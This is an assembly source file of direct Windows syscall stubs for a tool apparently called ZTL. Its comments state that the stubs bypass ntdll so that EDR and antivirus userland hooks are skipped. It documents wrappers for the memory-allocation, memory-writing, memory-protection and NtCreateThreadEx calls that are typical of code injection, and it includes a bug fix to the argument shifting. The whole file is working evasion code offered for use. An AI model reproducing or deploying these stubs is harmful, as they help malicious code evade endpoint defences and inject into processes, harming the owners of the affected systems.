# =============================================================================
# Direct Syscall Stubs for ZTL (GAS/AT&T syntax for MinGW)
# =============================================================================
# These ASM stubs execute syscalls directly without going through ntdll.dll
# This completely bypasses any userland API hooks that EDR/AV might install.
#
# CALLING CONVENTION — OUR WRAPPER DESIGN:
#   Our do_syscall_Xargs stubs are called as:
#       do_syscall_4args(ssn, a1, a2, a3, a4)
#   which means on entry:
#       RCX = ssn   (syscall number)
#       RDX = a1    (syscall arg 1)
#       R8  = a2    (syscall arg 2)
#       R9  = a3    (syscall arg 3)
#       [RSP+0x28] = a4 (syscall arg 4, past the shadow space)
#
#   The Windows kernel expects syscall args as:
#       R10 = a1    (kernel arg 1 — rcx is clobbered by SYSCALL)
#       RDX = a2    (kernel arg 2)
#       R8  = a3    (kernel arg 3)
#       R9  = a4    (kernel arg 4)
#       [RSP+0x28] = a5 (kernel arg 5)
#       ...
#       EAX = ssn
#
#   THE BUG (fixed here): old stubs did ONLY "mov r10, rdx; mov eax, ecx".
#   That sets R10=a1 and EAX=ssn, but leaves RDX=a1 (not a2), R8=a2 (not a3),
#   R9=a3 (not a4). Kernel received completely wrong arguments 2-N.
#   EVERY stub must shift the argument chain.
#
# STACK NOTES:
#   - [RSP+0x00] = return address (pushed by CALL to us)
#   - [RSP+0x08..0x27] = 32-byte shadow space (allocated by C caller)
#   - [RSP+0x28] = a4 (our 5th param), [RSP+0x30] = a5, ...
#   - DO NOT sub rsp inside stubs. Caller already set up shadow space.
#   - R11 is volatile (clobbered by SYSCALL instruction itself), safe as scratch.
# =============================================================================

.intel_syntax noprefix

.text

# =============================================================================
# Generic syscall — for 1-arg syscalls ONLY (NtClose, NtResumeThread, etc.)
#
# For syscalls with 2+ args use do_syscall_4args / do_syscall_8args / etc.
# The variadic nature makes it impossible to shift stack args generically.
# We shift the first 4 register args unconditionally (safe for ≤4 arg syscalls
# because kernel ignores unused arg registers for shorter-arg syscalls).
#
# Entry: rcx=ssn, rdx=a1, r8=a2, r9=a3, [rsp+0x28]=a4
# =============================================================================
.global do_syscall
.global _do_syscall
do_syscall:
_do_syscall:
    mov r10, rdx            # r10 = a1 (kernel arg1)
    mov rdx, r8             # rdx = a2 (kernel arg2)
    mov r8, r9              # r8  = a3 (kernel arg3)
    mov r9, [rsp+0x28]      # r9  = a4 (kernel arg4, read before eax clobbers nothing)
    mov eax, ecx            # eax = ssn
    syscall
    ret

# =============================================================================
# 4-argument syscall
# Used for: NtFreeVirtualMemory (4 kernel args)
#
# Entry: rcx=ssn, rdx=a1, r8=a2, r9=a3, [rsp+0x28]=a4
# After:  r10=a1, rdx=a2, r8=a3, r9=a4, eax=ssn
# =============================================================================
.global do_syscall_4args
.global _do_syscall_4args
do_syscall_4args:
_do_syscall_4args:
    mov r10, rdx            # r10 = a1
    mov rdx, r8             # rdx = a2 (was stuck at a1 — FIXED)
    mov r8, r9              # r8  = a3 (was stuck at a2 — FIXED)
    mov r9, [rsp+0x28]      # r9  = a4 (was missing entirely — FIXED)
    mov eax, ecx            # eax = ssn
    syscall
    ret

# =============================================================================
# 8-argument syscall
# Used for: NtAllocateVirtualMemory(6), NtProtectVirtualMemory(5),
#           NtWriteVirtualMemory(5), NtQueryInformationProcess(5)
#
# Entry: rcx=ssn, rdx=a1, r8=a2, r9=a3
#        [rsp+0x28]=a4, [rsp+0x30]=a5, [rsp+0x38]=a6, [rsp+0x40]=a7, [rsp+0x48]=a8
#
# Kernel needs:
#        r10=a1, rdx=a2, r8=a3, r9=a4
#        [rsp+0x28]=a5, [rsp+0x30]=a6, [rsp+0x38]=a7, [rsp+0x40]=a8
#
# Strategy:
#   1. Save a4 from [rsp+0x28] into r10 (temp) before overwriting that slot.
#   2. Shift stack slots up by one: a5→[rsp+0x28], a6→[rsp+0x30], etc.
#   3. Shift register args: use r11 as scratch to hold a1 during chain move.
#      (r11 is volatile — clobbered by SYSCALL anyway, safe as scratch)
# =============================================================================
.global do_syscall_8args
.global _do_syscall_8args
do_syscall_8args:
_do_syscall_8args:
    # --- Step 1: Save a4 from stack before overwriting [rsp+0x28] ---
    mov r10, [rsp+0x28]     # r10 = a4 (temp; needed for r9 later)

    # --- Step 2: Shift stack args up by one slot ---
    mov r11, [rsp+0x30]     # r11 = a5
    mov [rsp+0x28], r11     # [rsp+0x28] = a5 (kernel arg5)
    mov r11, [rsp+0x38]     # r11 = a6
    mov [rsp+0x30], r11     # [rsp+0x30] = a6 (kernel arg6)
    mov r11, [rsp+0x40]     # r11 = a7
    mov [rsp+0x38], r11     # [rsp+0x38] = a7 (kernel arg7)
    mov r11, [rsp+0x48]     # r11 = a8
    mov [rsp+0x40], r11     # [rsp+0x40] = a8 (kernel arg8)

    # --- Step 3: Shift register args ---
    # r10 = a4 (saved in step 1), need: r10=a1, rdx=a2, r8=a3, r9=a4
    mov r11, rdx            # r11 = a1 (save before rdx is overwritten)
    mov rdx, r8             # rdx = a2
    mov r8, r9              # r8  = a3
    mov r9, r10             # r9  = a4 (was saved in r10)
    mov r10, r11            # r10 = a1 (restore from r11)
    mov eax, ecx            # eax = ssn
    syscall
    ret

# =============================================================================
# 11-argument syscall
# Used for: NtCreateThreadEx (11 kernel args)
#
# Entry: rcx=ssn, rdx=a1, r8=a2, r9=a3
#        [rsp+0x28]=a4, [rsp+0x30]=a5, [rsp+0x38]=a6, [rsp+0x40]=a7, [rsp+0x48]=a8
#        [rsp+0x50]=a9, [rsp+0x58]=a10, [rsp+0x60]=a11
#
# Kernel needs:
#        r10=a1, rdx=a2, r8=a3, r9=a4
#        [rsp+0x28]=a5, [rsp+0x30]=a6, [rsp+0x38]=a7, [rsp+0x40]=a8, [rsp+0x48]=a9
#        [rsp+0x50]=a10, [rsp+0x58]=a11
# =============================================================================
.global do_syscall_11args
.global _do_syscall_11args
do_syscall_11args:
_do_syscall_11args:
    # --- Step 1: Save a4 from [rsp+0x28] before overwriting ---
    mov r10, [rsp+0x28]     # r10 = a4 (temp)

    # --- Step 2: Shift 7 stack slots up by one ---
    mov r11, [rsp+0x30]     # r11 = a5
    mov [rsp+0x28], r11     # [rsp+0x28] = a5 (kernel arg5)
    mov r11, [rsp+0x38]     # r11 = a6
    mov [rsp+0x30], r11     # [rsp+0x30] = a6 (kernel arg6)
    mov r11, [rsp+0x40]     # r11 = a7
    mov [rsp+0x38], r11     # [rsp+0x38] = a7 (kernel arg7)
    mov r11, [rsp+0x48]     # r11 = a8
    mov [rsp+0x40], r11     # [rsp+0x40] = a8 (kernel arg8)
    mov r11, [rsp+0x50]     # r11 = a9
    mov [rsp+0x48], r11     # [rsp+0x48] = a9 (kernel arg9)
    mov r11, [rsp+0x58]     # r11 = a10
    mov [rsp+0x50], r11     # [rsp+0x50] = a10 (kernel arg10)
    mov r11, [rsp+0x60]     # r11 = a11
    mov [rsp+0x58], r11     # [rsp+0x58] = a11 (kernel arg11)

    # --- Step 3: Shift register args (same as 8-arg) ---
    mov r11, rdx            # r11 = a1
    mov rdx, r8             # rdx = a2
    mov r8, r9              # r8  = a3
    mov r9, r10             # r9  = a4
    mov r10, r11            # r10 = a1
    mov eax, ecx            # eax = ssn
    syscall
    ret
